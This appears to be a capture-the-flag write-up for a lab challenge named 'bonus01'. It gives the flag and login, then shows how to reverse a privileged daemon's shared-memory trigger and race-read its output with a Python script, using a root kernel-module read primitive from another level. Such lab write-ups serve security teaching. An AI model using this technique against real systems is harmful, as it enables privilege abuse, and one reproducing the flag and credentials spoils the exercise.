# bonus01

Flag: `fa6v5ateaw21peobuub8ipe6s`

Entry: `ssh bonus01@<vm> -p 4242` password `bonus01`.

**Step 1.** Look at the service and the shared memory file:

```bash
systemctl cat ng.service
ls -la /dev/shm/ng_channel
ls -la /opt/snowcrash/bonus01/ng
```

**What we find.** `ng` runs as `flagbonus01`, opens
`/ng_channel` (mode 0666, 64 bytes) and polls it. The binary is not
readable to us.

**Step 2.** Since we cannot read the binary directly, extract its bytes
through the bonus05 primitive (a kernel module reading arbitrary paths
with root credentials) and disassemble locally. The hot loop:

```
mov (%rbx), %eax
xor %ah, %ah
cmp $0x13370042, %eax
jne polling
```

The trigger is a 32 bit little endian value `42 00 37 13` at offset 0
(byte 1 is masked). On match the daemon writes the flag starting at
offset 12 for one poll window (~2 s) before overwriting.

**Step 3.** Write the magic and race read the response:

```bash
python3 - <<'PY'
import mmap, os, time
fd = os.open("/dev/shm/ng_channel", os.O_RDWR)
m  = mmap.mmap(fd, 64)
m[0:8] = bytes.fromhex("4200371300000000")
for _ in range(400):
    d = bytes(m[:64])
    if any(b for b in d[8:]):
        print(bytes(b for b in d if 32 <= b < 127).decode())
        break
    time.sleep(0.005)
PY
# fa6v5ateaw21peobuub8ipe6s
```

See also `resources/ng_pwn.py`.
